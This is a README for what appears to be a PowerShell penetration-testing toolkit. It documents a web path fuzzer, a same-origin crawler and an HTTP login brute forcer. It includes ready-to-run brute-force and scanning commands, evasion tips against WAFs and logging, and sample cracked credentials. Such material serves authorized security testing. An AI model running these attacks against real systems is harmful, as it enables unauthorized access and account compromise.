# web/

HTTP enumeration and login attacks using native PowerShell. No curl, no gobuster, no hydra — everything goes through `Invoke-WebRequest` with regex-based parsing.

---

## Scripts

### `fuzzer.ps1` — HTTP path fuzzer

**ATT&CK:** T1595.003 — Active Scanning: Wordlist Scanning

Iterates a wordlist against a base URL and reports paths that return interesting HTTP status codes. Progress is shown via `Write-Progress`; matching paths print to the console immediately above it. Optional delay parameter prevents triggering rate limiting or WAF rules.

```powershell
# Basic fuzz with default interesting codes (200,301,302,401,403,500)
.\fuzzer.ps1 -Url http://192.168.1.10 -Wordlist .\common.txt

# Only report 200s and 403s, 5s timeout, save to file
.\fuzzer.ps1 -Url http://10.10.10.10:8080 -Wordlist .\paths.txt -Codes 200,403 -TimeoutSec 5 -OutFile results.txt

# Throttle to 100ms between requests to avoid WAF triggering
.\fuzzer.ps1 -Url http://target.local -Wordlist .\paths.txt -DelayMs 100
```

**Output:**
```
[*] Fuzzing http://192.168.1.10 — 4614 paths — interesting codes: 200,301,302,401,403,500
[+] /index.html -> 200
[+] /robots.txt -> 200
[+] /admin -> 403
[+] /cgi-bin -> 301
[*] Done. 4 hit(s) found.
```

**Color coding:**
| Code | Color | Meaning |
|------|-------|---------|
| 2xx | Green | Found and accessible |
| 301/302 | Yellow | Redirect — follow manually |
| 401/403 | Yellow | Exists but restricted |
| 5xx | Red | Server error — potentially exploitable |

**How it works:**

```powershell
$resp = Invoke-WebRequest -Uri $target -UseBasicParsing -TimeoutSec $TimeoutSec -ErrorAction Stop
$code = [int]$resp.StatusCode
```

`-UseBasicParsing` skips IE's HTML parsing engine — required on Server Core and systems without the Desktop Experience feature. PowerShell throws `WebException` on non-2xx responses, so 4xx/5xx codes are extracted from `$_.Exception.Response.StatusCode` in the catch block. Runs sequentially — intentional, to stay predictable without thread coordination overhead.

**OPSEC:** Event 4104 (ScriptBlock logging). Each request appears in the target's access logs as a `GET` from the PS `Invoke-WebRequest` user-agent. Use `-DelayMs` and a custom `-TimeoutSec` to tune noise level.

---

### `crawler.ps1` — Recursive web crawler

**ATT&CK:** T1595.003 — Active Scanning: Wordlist Scanning

Recursively discovers URLs by extracting `href` links from each page using regex. BFS traversal with a `Generic.Queue` and a `HashSet` visited set. Stays within the same origin — external links are discarded. Useful as a first step to map an application before fuzzing or credential attacks.

```powershell
# Crawl and print all discovered URLs
.\crawler.ps1 -Url http://192.168.1.10

# Limit to 2 levels deep, save URL list
.\crawler.ps1 -Url http://10.10.10.10:8080 -MaxDepth 2 -OutFile urls.txt

# Throttle and deep-crawl, save for chaining into brute_login
.\crawler.ps1 -Url http://target.local -MaxDepth 3 -DelayMs 200 -OutFile urls.txt
```

**Output:**
```
[*] Crawling http://192.168.1.10
[+] http://192.168.1.10
[+] http://192.168.1.10/login
[+] http://192.168.1.10/about
[+] http://192.168.1.10/directorio
[*] Crawl complete — 4 URL(s) discovered.
[*] Saved to urls.txt
```

**How it works:**

BFS ordering is maintained by a typed queue:

```powershell
$queue = [System.Collections.Generic.Queue[object]]::new()
$queue.Enqueue(@($url, $depth))
```

Link extraction uses a single regex pass over raw HTML:

```powershell
[regex]::Matches($html, '(?i)href\s*=\s*["'']([^"'']+)["'']')
```

`Normalize-Url` resolves relative paths (`../foo`, `/bar`, `baz`) against the current page URL. Only URLs whose origin matches the seed are enqueued — cross-origin links are dropped silently. The `HashSet` deduplication is O(1) per lookup.

**OPSEC:** Event 4104. Sequential GET requests visible in target access logs. `-MaxDepth 0` (default) crawls without a depth limit — set a depth to control request volume.

**Chaining with other scripts:**

```powershell
# Crawl first, then fuzz all discovered paths
.\crawler.ps1 -Url http://10.10.10.10 -OutFile urls.txt
.\fuzzer.ps1  -Url http://10.10.10.10 -Wordlist .\common.txt -OutFile hits.txt
```

---

### `brute_login.ps1` — HTTP login brute forcer

**ATT&CK:** T1110.001 — Brute Force: Password Guessing

Attacks HTTP login forms with a password list. Detection is flexible — define what a successful response looks like via a success string (`-SuccessStr`) or a failure string (`-FailStr`). Supports single user or a user list, custom POST body templates, and rate limiting to avoid account lockouts.

```powershell
# Detect success by response containing "Welcome"
.\brute_login.ps1 -Url http://10.10.10.10/login -Wordlist .\pass.txt -User admin -SuccessStr "Welcome"

# Detect success by failure string disappearing from response
.\brute_login.ps1 -Url http://10.10.10.10/login -Wordlist .\pass.txt -User admin -FailStr "Invalid credentials"

# Custom POST fields, user list, 500ms delay, stop on first hit
.\brute_login.ps1 -Url http://corp.local/auth -Wordlist .\pass.txt -UserFile .\users.txt `
    -Data "mail=__USER__&p=__PASS__" -FailStr "error" -DelayMs 500 -StopOnFirst

# Save valid credentials to file
.\brute_login.ps1 -Url http://10.10.10.10/login -Wordlist .\pass.txt -User admin -FailStr "Incorrect" -OutFile creds.txt
```

**Output:**
```
[*] Attacking user: admin — 347 passwords
[+] VALID: admin : Acero2024
[*] Done.
[*] Valid credentials saved to creds.txt
```

**How detection works:**

| Parameter | Logic |
|-----------|-------|
| `-SuccessStr "string"` | Hit when response body **contains** the string |
| `-FailStr "string"` | Hit when response body **does not contain** the string |

Use `-FailStr` with the error message shown on failed logins — it's more reliable than `-SuccessStr` because success pages vary, but error messages tend to be consistent.

**How it works:**

```powershell
$body = $Data -replace '__USER__', $TargetUser -replace '__PASS__', $password
Invoke-WebRequest -Uri $Url -Method POST -Body $body -UseBasicParsing -TimeoutSec $TimeoutSec
```

Non-2xx responses (401, 403) are caught as `WebException` and the response body is still read via `GetResponseStream()` — some applications return error bodies on 4xx. The `-replace` substitution is applied in-place per attempt, so custom field names and multi-field templates work without modification.

**POST body template:** Use `__USER__` and `__PASS__` as placeholders in `-Data`. They are substituted per request:
```powershell
-Data "username=__USER__&password=__PASS__&_token=abc123"
```

**Tip — Get the POST body from the browser:** Open DevTools → Network → submit the login form → copy the request body and replace credential values with `__USER__` and `__PASS__`.

**OPSEC:** Event 4104 (ScriptBlock logging). Every attempt generates a POST entry in the target's access logs. Account lockout policies apply — always use `-DelayMs` in production engagements and verify the lockout threshold before running against a user list.

**Pipeline with crawler:**
```powershell
# Crawl to find the login endpoint, then attack it
.\crawler.ps1 -Url http://corp.target -MaxDepth 2 -OutFile urls.txt
.\brute_login.ps1 -Url http://corp.target/login -Wordlist .\rockyou_top1k.txt `
    -User admin@corp.target -FailStr "Incorrect password"
```
